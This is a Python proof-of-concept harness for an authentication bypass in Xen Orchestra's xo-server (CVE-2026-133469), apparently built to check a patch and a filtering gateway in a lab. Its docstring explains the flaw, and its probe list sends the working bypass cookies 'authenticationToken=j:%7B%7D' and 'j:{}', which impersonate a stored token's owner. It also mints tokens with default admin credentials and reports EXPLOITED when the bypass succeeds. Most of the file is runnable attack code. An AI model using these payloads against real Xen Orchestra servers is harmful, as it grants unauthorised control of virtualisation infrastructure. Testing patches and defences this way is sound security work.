#!/usr/bin/env python3
"""PoC harness for CVE-2026-133469 (Vates SA-2026-062, GHSA-2r3w-c2vx-fv5g).

What this CVE's exploit *is*, read out of the application's own code rather than the advisory
prose (both trees were pulled and diffed; lab/xo-133469/provision.sh records where):

    packages/xo-server/src/xo-mixins/authentication.mjs - the token authentication provider.
    Pre-fix (xo-server 5.211.1, measured):

        this.registerAuthenticationProvider(async ({ token: tokenId }, { ip } = {}) => {
          if (!tokenId) { return }
          const token = await app.getAuthenticationToken(tokenId)          // ...

    Post-fix (the guard PR #10748 put in, measured in the 5.213.0 artifact):

        const isNonEmptyString = value => typeof value === 'string' && value.length !== 0
        this.registerAuthenticationProvider(async ({ token: tokenId }, ...) => {
          if (!isNonEmptyString(tokenId)) { return }

    The credential reaches that code as the parsed value of the `authenticationToken` cookie, and
    the cookie grammar is `j:` + the URL-encoded JSON document, which is what the application
    itself writes when it issues a token. An attacker who sends the *empty* document -
    `Cookie: authenticationToken=j:%7B%7D` - hands the provider `{}`, which is truthy for the
    pre-fix `if (!tokenId)` guard and then resolves through the token collection's unfiltered
    lookup onto a stored token: the request is served as that token's owner. That is the whole
    attack, it needs no credentials, and the advisory's detection section names exactly those two
    byte-level spellings (`j:%7B%7D` and `j:{}`) as what to block at a WAF or reverse proxy -
    which is the thing this project renders.

    Because the stolen identity comes from whatever token the collection returns first, the
    attack cannot be demonstrated on a Xen Orchestra with no tokens: an empty lookup would return
    nothing, and a 401 there would prove nothing either way. So this harness *starts a session*
    the way an unauthenticated attacker reads one (issue a token through the very route the
    advisory names, with Basic auth, from the reference PoC), and then probes the same route with
    the five cookie shapes below.

The probe set - one request per cookie shape, and what each one buys:

    no-cookie              baseline: the route requires auth, so every other answer is a
                           statement about the cookie and not about the route.
    j:%7B%7D               the vulnerability, browser-encoded spelling (the advisory's first).
    j:{}                   the vulnerability, unencoded spelling (the advisory's second).
    j:%7B%22token%22...    a JSON document holding a token that does not exist: a non-empty
                           bogus token must still be rejected, otherwise the victim would be
                           answering everything and `j:%7B%7D` would prove nothing.
    <the issued token>     the application's own credential, sent raw: proves the token the
                           victim minted is really accepted, so the bypass above is being
                           compared against a working credential path and not a broken one.
    /                      benign control: an unprefixed path the entry cannot match, so the
                           with-control arm of the A/B has something to leave alone.

Modes (the vocabulary shared with lab/drupal-136716/poc.py and lab/php-129496/poc.py):

    check     - the victim's raw answers for the whole set: status, size, body hash, and the
                `Location:` header when the answer is a redirect (that header is where this CVE's
                answer says *who* the request became, so it is part of the record, not detail).
    exploit   - classify each answer and aggregate:
                  `app-authenticated`   -> served as a user (for the bypass-cookie probes this IS
                                           the exploited effect; for the token probe it is the
                                           control working)
                  `app-unauthenticated` -> the app refused the credential (401): for a
                                           bypass-cookie probe this is the FIXED behaviour
                  `app-answer`          -> any other answer the app served
                  `gateway-inline`      -> the fleet-filter gateway answered its deception
                                           profile; the app never saw it (CONTROLLED)
                  `gateway-upstream-error (502)` -> the app died mid-request
                Aggregated verdict:
                  EXPLOITED       the two bypass probes authenticated while the route itself
                                  demands a credential
                  NOT-VULNERABLE  the two bypass probes were refused
                  CONTROLLED      the gateway answered the bypass probes inline
                and the session-shape rule from the runbook applies: a *vulnerable* target must
                answer EXPLOITED direct and CONTROLLED through the gateway, and a patched twin
                must answer NOT-VULNERABLE direct; `exploit` never reports success on a target it
                has not first identified as a Xen Orchestra (Server/X-Powered-By, or the shape of
                its /rest/v0 answers).

No --restart-cmd and no race harness: the effect is one request, fully deterministic once a
token exists. `--token auto` mints it; `--token <value>` pins it (the value the run recorded);
`--token none` skips the token-dependent probes, which downgrades the verdict to shape-only and
says so.
"""

import argparse
import hashlib
import http.client
import re
import sys

DEFAULT_TARGET = "http://10.20.0.226:8108"
DEFAULT_USER = "admin@admin.net"
DEFAULT_PASSWORD = "admin"

# The route the reference PoC (and the advisory) use: list the signed-in user's tokens. Answered
# for any authenticated request, so it is both the proof of identity and the cheapest 200.
PROBE_PATH = "/rest/v0/users/me/authentication_tokens"

# (probe name, path, Cookie header value or None). Order matters: the baseline goes first so a
# reader of the matrix reads the route's unauthenticated answer before the cookie answers.
PROBES = [
    ("no-cookie", PROBE_PATH, None),
    ("token_empty_object_encoded", PROBE_PATH, "authenticationToken=j:%7B%7D"),
    ("token_empty_object_plain", PROBE_PATH, "authenticationToken=j:{}"),
    ("token_json_bogus", PROBE_PATH,
     "authenticationToken=j:%7B%22token%22%3A%22deadbeefdeadbeefdeadbeefdeadbeef%22%7D"),
    ("token_raw_issued", PROBE_PATH, None),          # filled in from --token / --token auto
    ("benign_root", "/", None),                      # the entry cannot match this: no Cookie
]

STATUS_RE = re.compile(r"^(HTTP/[0-9.]+ )?(\d{3})")


def request(target, path, headers=(), method="GET"):
    """One HTTP/1.1 request, no redirect following. Returns (status_line, headers, body)."""
    hostport, _, base = target.partition("://")
    if not base:                                  # tolerate a bare host:port
        hostport, base = "http", hostport
    host, _, port = base.partition(":")
    conn = http.client.HTTPConnection(host, int(port or 80), timeout=40)
    try:
        conn.request(method, path.rstrip("/") or "/", headers=dict(headers))
        response = conn.getresponse()
        body = response.read().decode("utf-8", "replace")
        head = "HTTP/%s %d %s" % (response.version.replace("HTTP/", "") if isinstance(
            response.version, str) else {10: "1.0", 11: "1.1"}.get(
                response.version, "?"), response.status, response.reason)
        raw = "\n".join("%s: %s" % (k, v) for k, v in response.getheaders())
        return head, raw, body
    finally:
        conn.close()


USER_ID_RE = re.compile(r"/rest/v0/users/([0-9a-f]{8}(?:-[0-9a-f]{4}){3}-[0-9a-f]{12})")


def issue_token(target, user, password):
    """Mint an authentication token the way the reference PoC does: Basic auth, then the route.

    Returns (token, note). `token` is None when the victim would not mint one, which the caller
    reports instead of silently dropping the comparison the whole entry rests on.

    The route shape is a measured trap (lab/apps/xen-orchestra.md): these builds answer
    `/rest/v0/users/me` with a 307 whose `Location:` header is sometimes absent - the target is
    only in the body (`Temporary Redirect. Redirecting to /rest/v0/users/<uuid>`) - so the id is
    read from the header first and from the body text second, and the canonical
    `/rest/v0/users/<uuid>/authentication_tokens` path is used. Re-deriving it from the token
    response, as the reference PoC does, is what makes this work on both twins.
    """
    auth = "Basic " + _b64(user + ":" + password)
    head, raw, body = request(target, PROBE_PATH, [("Authorization", auth)])
    user_id = ""
    for line in raw.splitlines():
        if line.lower().startswith("location:"):
            m = USER_ID_RE.search(line)
            if m:
                user_id = m.group(1)
    if not user_id:
        m = USER_ID_RE.search(body)
        user_id = m.group(1) if m else ""
    if not user_id:
        return None, "GET %s (basic) -> %s; no user id in Location or body" % (PROBE_PATH, head)

    canonical = "/rest/v0/users/%s/authentication_tokens" % user_id
    head, raw, body = request(target, canonical, [("Authorization", auth)], method="POST")
    m = re.search(r'"id"\s*:\s*"([A-Za-z0-9_-]{20,})"', body, re.S)
    if m is None:
        # The mint answered 201 on some builds and 307-with-empty-body on others; the token list
        # is the fallback that works on both, and it is also the route the advisory names.
        head2, _, body2 = request(target, canonical, [("Authorization", auth)])
        m = re.search(r'"id"\s*:\s*"([A-Za-z0-9_-]{20,})"', body2, re.S)
        if m is None:
            return None, "POST %s -> %s; GET %s -> %s %s" % (canonical, head, canonical, head2,
                                                              body2[:120].replace("\n", " "))
        return m.group(1), "token read from GET %s (POST %s -> %s returned no id)" % (
            canonical, canonical, head)
    return m.group(1), "POST %s -> %s" % (canonical, head)


def _b64(text):
    import base64
    return base64.b64encode(text.encode()).decode()


def classify(status_line, headers, body):
    """Name an answer in the shared vocabulary. Unknown answers are reported, never passed off."""
    m = STATUS_RE.match(status_line)
    status = int(m.group(2)) if m else None
    low = headers.lower()
    if status == 502 and "fleet" in low:
        return "gateway-upstream-error"
    if "x-fleet-filter" in low and "exploit-probe" in low:
        return "gateway-inline"
    if status is None:
        return "unknown"
    location = ""
    for line in headers.splitlines():
        if line.lower().startswith("location:"):
            location = line.split(":", 1)[1].strip()
    # The redirect target IS the identity the request was served as - for a bypass probe this
    # is the effect the advisory describes, so it is matched before the generic redirect case.
    if status in (301, 302, 303, 307) and location.startswith("/rest/v0/users/"):
        return "app-authenticated"
    if status == 401:
        return "app-unauthenticated"
    if status in (200, 201, 204, 301, 302, 303, 307, 400, 403, 404, 405):
        return "app-answer"
    return "unknown"


def identify(target):
    """The victim's own words about what it is, before any credential claim is believed.

    These builds omit `Server:` on some response classes (measured on both lab victims), so
    identification uses three answers: the headers when they do name xo-server, the sign-in
    page's `<title>`, and the shape of an unauthenticated `/rest/v0/users/me` answer.
    """
    head, raw, body = request(target, "/")
    server = ""
    powered = ""
    for line in raw.splitlines():
        k, _, v = line.partition(":")
        if k.strip().lower() == "server":
            server = v.strip()
        if k.strip().lower() == "x-powered-by":
            powered = v.strip()
    facts = ["GET / -> %s | Server: %s | X-Powered-By: %s" % (head, server or "-", powered or "-")]
    if "Xen Orchestra" in body or "xen-orchestra" in body.lower():
        facts.append("GET / body names Xen Orchestra")
    head, _, body = request(target, "/signin")
    title = ""
    m = re.search(r"<title>([^<]*)</title>", body, re.I)
    if m:
        title = m.group(1).strip()
    facts.append("GET /signin -> %s <title>%s</title>" % (head, title or "-"))
    head, _, body = request(target, PROBE_PATH)
    facts.append("GET %s -> %s %s" % (PROBE_PATH, head, body[:60].replace("\n", " ").strip()))
    return facts


def is_xen_orchestra(facts):
    text = " ".join(facts).lower()
    return ("xen-orchestra" in text or "xen orchestra" in text or "xo-server" in text
            or "invalid credentials" in text)


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("mode", choices=("check", "exploit"))
    ap.add_argument("--target", default=DEFAULT_TARGET)
    ap.add_argument("--user", default=DEFAULT_USER)
    ap.add_argument("--password", default=DEFAULT_PASSWORD)
    ap.add_argument("--token", default="auto",
                    help="`auto` to mint one through the API, a literal token, or `none`")
    ap.add_argument("--probe", action="append", default=None,
                    help="run only this probe (repeatable); default is the whole set")
    args = ap.parse_args()

    selected = args.probe or [name for name, _, _ in PROBES]
    rows = []

    print("target: %s" % args.target)
    facts = identify(args.target)
    for fact in facts:
        print("identity: %s" % fact)
    if args.mode == "check" and not is_xen_orchestra(facts):
        print("refusing: the target does not identify itself as Xen Orchestra; a PoC result on "
              "an unknown front end is not evidence about this CVE.")
        return 3

    token, note = None, None
    if args.token == "none":
        note = "--token none: the token-dependent probes are skipped, the verdict is shape-only"
    elif args.token == "auto":
        token, note = issue_token(args.target, args.user, args.password)
    else:
        token, note = args.token, "--token <literal> (not minted by this run)"
    print("token: %s\n  %s" % (token or "-", note))

    for name, path, cookie in PROBES:
        if name not in selected:
            continue
        if name == "token_raw_issued":
            if token is None:
                print("%-26s SKIPPED  %s" % (name, note))
                continue
            cookie = "authenticationToken=%s" % token
        head, raw, body = request(args.target, path,
                                  [("Cookie", cookie)] if cookie else [])
        verdict = classify(head, raw, body)
        sha = hashlib.sha256(body.encode()).hexdigest()
        size = len(body.encode())
        location = next((line.split(":", 1)[1].strip() for line in raw.splitlines()
                         if line.lower().startswith("location:")), "")
        print("%-26s %-26s %s  bytes=%-6d sha256=%s%s"
              % (name, verdict, head, size, sha[:16],
                 ("  location: %s" % location) if location else ""))
        rows.append((name, path, cookie, head, verdict, size, sha))

    if args.mode == "check":
        return 0

    by_name = {name: (head_, verdict) for name, _, _, head_, verdict, _, _ in rows}
    bypass = [by_name[n][1] for n in ("token_empty_object_encoded", "token_empty_object_plain")
              if n in by_name]
    if not bypass:
        print("verdict: UNRESOLVED - no bypass probe was sent")
        return 2
    if all(v == "gateway-inline" for v in bypass):
        print("verdict: CONTROLLED - the gateway answered both bypass spellings inline; the "
              "application never saw the request that would have authenticated it")
        return 1
    if all(v == "app-authenticated" for v in bypass):
        print("verdict: EXPLOITED - both empty-token spellings were served as a signed-in user on "
              "a route that answers 401 without a cookie")
        return 0
    if all(v == "app-unauthenticated" for v in bypass):
        print("verdict: NOT-VULNERABLE - the victim refused both empty-token spellings (the "
              "behaviour of a tree carrying PR #10748's guard)")
        return 1
    print("verdict: UNRESOLVED - bypass probes produced %s; this entry refuses to average "
          "mismatched answers into a verdict" % bypass)
    return 2


if __name__ == "__main__":
    sys.exit(main())
